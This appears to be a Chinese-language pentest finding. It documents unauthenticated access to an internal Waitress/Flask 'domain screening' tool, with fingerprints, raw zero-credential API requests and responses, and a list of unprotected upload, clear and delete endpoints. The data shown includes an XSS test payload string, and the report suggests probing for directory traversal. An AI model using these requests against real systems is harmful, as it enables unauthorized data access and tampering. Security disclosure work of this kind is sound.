# 「域名筛选 · 批次」内部工具 未授权访问（Waitress/Flask）

## 指纹
- 监听非标端口（本例 :6789），响应头 `Server: waitress`
- 首页 `<title>域名筛选 · 批次</title>`，另有 `/new`（上传截图页）、`/s/<id>`、`/e/<id>`
- 无登录页、无 Set-Cookie、无 401；未知路径返回 Flask 默认 404（约 207B）
- 数据模型：批次 `id` 形如 `yyyymmdd-xxxxx`（如 `20261015-qosxa`），每批次含 `n/ok/judged/cleared/who/created` 与 `items[]`

## 实测请求（全部 200，零凭据）

### 0) 首页
```
GET / HTTP/1.1
Host: <IP>:6789
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Connection: close

HTTP/1.1 200 OK
Server: waitress
Content-Length: 6388
<title>域名筛选 · 批次</title>
```

### 1) 全部批次元数据（54 条）
```
GET /api/batches HTTP/1.1
Host: <IP>:6789
Accept: */*

HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 15698

[{"id":"20261105-c25ag","title":"i6140-xss-probe","n":1,"ok":1,"judged":1,
  "cleared":0,"created":1793856254.3,"who":{...}}, ...]
```

### 2) 单批次完整明细（OCR 结果 + 文件 + 缩略图）
```
GET /api/batch/20261015-qosxa HTTP/1.1
Host: <IP>:6789

HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 15509

{"id":"20261015-qosxa","created":1792008563.5,
 "items":[{"id":"c8276beb74","domain":"\"><img src=x onerror=alert(document.domain)>",
           "file":"c8276beb74.png","ocr":"notext","thumb":"c8276beb74_t.webp"}, ...]}
```
> 注：该批次 contents 中含测试用 XSS payload 字符串，说明工具亦被当成探针结果的存放处；这些文本仅是数据，未在该端口被渲染执行。

### 3) 导出结果
```
GET /api/batch/20261015-qosxa/result.txt?only=ok HTTP/1.1
Host: <IP>:6789

HTTP/1.1 200 OK
Content-Type: text/plain; charset=utf-8
Content-Length: 44

"><img src=x onerror=alert(document.domain)>
```

### 4) 管理动作（从 /new 页面 JS 中提取，本次未执行）
```
GET /new  -> 200, <title>域名筛选 · 上传截图</title>

fetch('/api/batch/'+bid+'/upload', {method:'POST', body:fd})   // multipart 截图上传
fetch('/api/batch/'+id+'/clear',  {method:'POST'})             // 清空批次判定
fetch('/api/batch/'+id,           {method:'DELETE'})           // 删除整个批次
fetch('/api/batch/'+bid+'/result.txt?only=ok')                 // 导出
```

## 判据汇总
| 检查 | 命中 |
|---|---|
| `Server: waitress` | 确认是 Python WSGI 小应用 |
| `/api/batches` 200 + JSON 数组 | 未授权读全量业务数据 |
| 无 `Set-Cookie` / 无 401 / 无登录页 | 整站无认证 |
| `/doesnotexist` 返回 Flask 404 | 排除 SPA 兜底造成的假 200 |

## 影响与后续面
- 业务数据泄露：运营方正在筛选的目标域名清单、截图、OCR 文本（含判定结论与经办人 who）
- 管理面未鉴权：`upload` / `clear` / `DELETE /api/batch/<id>` 均为匿名可达状态（未执行验证）
- 后续可查：`who` 字段中的经办人信息、`thumb`/图片路径是否能穿越目录取到原图、上传功能是否可写入任意内容

## 边界说明
本次仅执行只读 GET。写接口（clear/delete/upload）虽从页面 JS 中确认存在，但按授权边界未触发；如需验证，用不存在的批次 id 做无副作用探测。